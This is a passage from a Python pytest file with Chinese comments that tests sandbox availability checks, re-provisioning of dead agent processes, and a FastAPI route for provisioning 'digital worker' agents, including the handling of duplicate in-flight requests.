            wrapper = CloudAgentSandbox(profile="self")
            with pytest.raises(TimeoutError, match="等待沙箱端口 7777"):
                await wrapper._wait_endpoint(fake_sandbox, 7777)

        # 超时前确实持续轮询（0.3s / 0.05s ≈ 6+ 次）
        assert fake_sandbox.get_endpoint.await_count >= 5


class TestEnsureAvailable:
    """``CloudAgentSandbox.ensure_available`` 沙箱可用性预检与预置恢复。

    覆盖需求两分支：
    - 沙箱不存在 → 数字员工不可用，不尝试重建（不触发 provision）；
    - 沙箱存在但 7777 未监听（进程死亡）→ provision 恢复一次，失败则不可用。
    """

    def _make_wrapper(self, client) -> CloudAgentSandbox:
        """按既有测试模式构造预置门面（patch 掉 SandboxClient / 配置读取）。"""
        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient", return_value=client),
            patch(
                "sandbox.cloud_agent_sandbox.get_sandbox_config",
                return_value=SimpleNamespace(),
            ),
            patch("webapi.provider.get_default_webapi_client"),
        ):
            return CloudAgentSandbox(profile="self")

    @pytest.mark.asyncio
    async def test_sandbox_missing_returns_unavailable_without_provision(self) -> None:
        """沙箱不存在（get_sandbox 返回 None）→ 不可用，不触发预置恢复。"""
        client = MagicMock()
        client.get_sandbox = AsyncMock(return_value=None)
        wrapper = self._make_wrapper(client)
        wrapper.provision = AsyncMock()

        ok, reason, agent_url = await wrapper.ensure_available(
            sandbox_id="sb-gone",
            digital_worker_id="dw-1",
            skills=[_SKILL],
        )

        assert ok is False
        assert "sb-gone" in reason
        assert agent_url is None
        client.get_sandbox.assert_awaited_once_with("sb-gone")
        wrapper.provision.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_healthy_endpoint_available_without_provision(self) -> None:
        """沙箱存在且 7777 endpoint 可用 → 直接可用，不触发预置恢复。"""
        fake_sandbox = MagicMock()
        fake_sandbox.get_endpoint = AsyncMock(
            return_value=SimpleNamespace(endpoint=_EP_ENDPOINT)
        )
        client = MagicMock()
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)
        wrapper = self._make_wrapper(client)
        wrapper.provision = AsyncMock()

        ok, reason, agent_url = await wrapper.ensure_available(
            sandbox_id="sb-1",
            digital_worker_id="dw-1",
            skills=[_SKILL],
        )

        assert ok is True
        assert reason == ""
        assert agent_url is None
        fake_sandbox.get_endpoint.assert_awaited_once_with(7777)
        wrapper.provision.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_dead_process_provisions_once_and_returns_agent_url(self) -> None:
        """沙箱存在但进程死亡（get_endpoint 抛错）→ 预置恢复一次，成功返回新 agent_url。"""
        fake_sandbox = MagicMock()
        fake_sandbox.get_endpoint = AsyncMock(side_effect=RuntimeError("端口未监听"))
        client = MagicMock()
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)
        wrapper = self._make_wrapper(client)
        wrapper.provision = AsyncMock(
            return_value={"sandbox_id": "sb-1", "agent_url": _AGENT_URL}
        )

        ok, reason, agent_url = await wrapper.ensure_available(
            sandbox_id="sb-1",
            digital_worker_id="dw-1",
            skills=[_SKILL],
        )

        assert ok is True
        assert reason == ""
        assert agent_url == _AGENT_URL
        # 预置恢复以 digital_worker_id 作 user_id、透传 skills 与 cli（默认 claudecode）
        wrapper.provision.assert_awaited_once_with(
            digital_worker_id="dw-1",
            skills=[_SKILL],
            cli="claudecode",
        )

    @pytest.mark.asyncio
    async def test_provision_failure_returns_unavailable(self) -> None:
        """预置恢复失败 → 按数字员工不可用处理，返回失败原因。"""
        fake_sandbox = MagicMock()
        fake_sandbox.get_endpoint = AsyncMock(side_effect=RuntimeError("端口未监听"))
        client = MagicMock()
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)
        wrapper = self._make_wrapper(client)
        wrapper.provision = AsyncMock(side_effect=RuntimeError("下载 skill 超时"))

        ok, reason, agent_url = await wrapper.ensure_available(
            sandbox_id="sb-1",
            digital_worker_id="dw-1",
            skills=[_SKILL],
        )

        assert ok is False
        assert "下载 skill 超时" in reason
        assert agent_url is None
        wrapper.provision.assert_awaited_once()


# ---------------------------------------------------------------------------
# POST /api/skill_digital_worker 路由
# ---------------------------------------------------------------------------


class TestCloudDigitalWorkerRouter:
    @pytest.fixture(autouse=True)
    def _isolate_dedup(self):
        """强制 in-flight 去重走进程内降级分支，并隔离注册表。

        测试环境无 Redis：把 ``digital_worker_inflight.get_async_redis_client`` 固定为
        None，保证去重行为确定（跨 pod 锁的 Redis 分支由 test_digital_worker_inflight
        单独覆盖）；每个用例前后清空进程内注册表，避免用例间串扰。
        """
        import digital_worker.provisioning as dwi

        with patch("digital_worker.provisioning.get_async_redis_client", return_value=None):
            dwi._inflight.clear()
            yield
            dwi._inflight.clear()

    def _make_app(self, wrapper) -> FastAPI:
        """构造挂载了预置路由的独立 FastAPI 应用。"""
        app = FastAPI()
        app.include_router(get_cloud_digital_worker_router(wrapper))
        return app

    @staticmethod
    async def _flush_background_tasks() -> None:
        """让后台预置 task 有机会执行完（路由用 asyncio.create_task 启动）。"""
        for _ in range(100):
            await asyncio.sleep(0)

    @pytest.mark.asyncio
    async def test_empty_digital_worker_id_returns_400(self) -> None:
        """digital_worker_id 为空返回 400，不触发预置。"""
        wrapper = MagicMock()
        wrapper.provision = AsyncMock()
        app = self._make_app(wrapper)
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://test"
        ) as client:
            resp = await client.post(
                CLOUD_DIGITAL_WORKER_PATH,
                json={"digital_worker_id": "   ", "skills": []},
            )
        assert resp.status_code == 400
        wrapper.provision.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_valid_request_returns_202_and_triggers_provision(self) -> None:
        """合法请求返回 202，且预置流程收到数字员工 id 与 skills。"""
        wrapper = MagicMock()
        wrapper.provision = AsyncMock()
        app = self._make_app(wrapper)

        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://test"
        ) as client:
            resp = await client.post(
                CLOUD_DIGITAL_WORKER_PATH,
                json={"digital_worker_id": "demo-agent", "skills": [_SKILL]},
            )

        assert resp.status_code == 202
        body = resp.json()
        assert body["status"] == "accepted"
        assert body["digital_worker_id"] == "demo-agent"
        assert body["task_id"]

        # 后台任务执行完后再校验预置参数
        await self._flush_background_tasks()
        wrapper.provision.assert_awaited_once()
        _, kwargs = wrapper.provision.await_args
        assert kwargs["digital_worker_id"] == "demo-agent"
        assert len(kwargs["skills"]) == 1
        assert kwargs["skills"][0].skill_name == "demo-skill"
        # 未传 cli 时默认 claudecode
        assert kwargs["cli"] == "claudecode"

    @pytest.mark.asyncio
    async def test_request_cli_passed_to_provision(self) -> None:
        """请求体携带 cli 时透传给预置流程。"""
        wrapper = MagicMock()
        wrapper.provision = AsyncMock()
        app = self._make_app(wrapper)

        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://test"
        ) as client:
            resp = await client.post(
                CLOUD_DIGITAL_WORKER_PATH,
                json={
                    "digital_worker_id": "demo-agent",
                    "skills": [_SKILL],
                    "cli": "claudecode",
                },
            )

        assert resp.status_code == 202
        await self._flush_background_tasks()
        wrapper.provision.assert_awaited_once()
        _, kwargs = wrapper.provision.await_args
        assert kwargs["cli"] == "claudecode"

    @pytest.mark.asyncio
    async def test_duplicate_request_while_inflight_returns_409(self) -> None:
        """同一 digital_worker_id 预置任务进行中，重复请求返回 409（含进行中 task_id）。

        用 ``asyncio.Event`` 挂起第一个 provision，确保第二个请求到达时第一个任务仍在
        进行中；放行后注册表清理，再次请求应恢复 202。去重按 digital_worker_id 隔离，
        其他数字员工不受影响。
        """
        wrapper = MagicMock()
        provision_released = asyncio.Event()

        async def _hanging_provision(**kwargs):
            await provision_released.wait()
            return {"sandbox_id": "sb-1"}

        wrapper.provision = AsyncMock(side_effect=_hanging_provision)
        app = self._make_app(wrapper)

        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://test"
        ) as client:
            first = await client.post(
                CLOUD_DIGITAL_WORKER_PATH,
                json={"digital_worker_id": "demo-agent", "skills": [_SKILL]},
            )
            assert first.status_code == 202
            first_task_id = first.json()["task_id"]

            # 第一个预置任务仍在进行中（provision 被 Event 挂起），重复请求被 409 拒绝
            second = await client.post(
                CLOUD_DIGITAL_WORKER_PATH,
                json={"digital_worker_id": "demo-agent", "skills": [_SKILL]},
            )
            assert second.status_code == 409
            body = second.json()
            assert body["status"] == "conflict"
            assert body["digital_worker_id"] == "demo-agent"
            assert body["task_id"] == first_task_id  # 携带进行中任务的 task_id

            # 去重按 digital_worker_id 隔离：其他数字员工不受影响，仍返回 202
            other = await client.post(
                CLOUD_DIGITAL_WORKER_PATH,
                json={"digital_worker_id": "other-agent", "skills": []},
            )
            assert other.status_code == 202

        # 放行第一个任务，等待完成清理注册表后，再次请求应恢复 202
        provision_released.set()
        await self._flush_background_tasks()

        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://test"
        ) as client:
            third = await client.post(
                CLOUD_DIGITAL_WORKER_PATH,
                json={"digital_worker_id": "demo-agent", "skills": [_SKILL]},
            )
            assert third.status_code == 202

    @pytest.mark.asyncio
    async def test_default_wrapper_constructed_when_not_passed(self) -> None:
        """未传 wrapper 时端点使用默认 CloudAgentSandbox 实例。"""
        with patch(
            "sandbox.cloud_agent_sandbox.CloudAgentSandbox"
        ) as wrapper_cls:
            wrapper_cls.return_value.provision = AsyncMock()
            app = self._make_app(None)

            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=app), base_url="http://test"
            ) as client:
                resp = await client.post(
                    CLOUD_DIGITAL_WORKER_PATH,
                    json={"digital_worker_id": "demo-agent", "skills": [_SKILL]},
                )

            assert resp.status_code == 202
            await self._flush_background_tasks()
            wrapper_cls.assert_called_once()
            wrapper_cls.return_value.provision.assert_awaited_once()
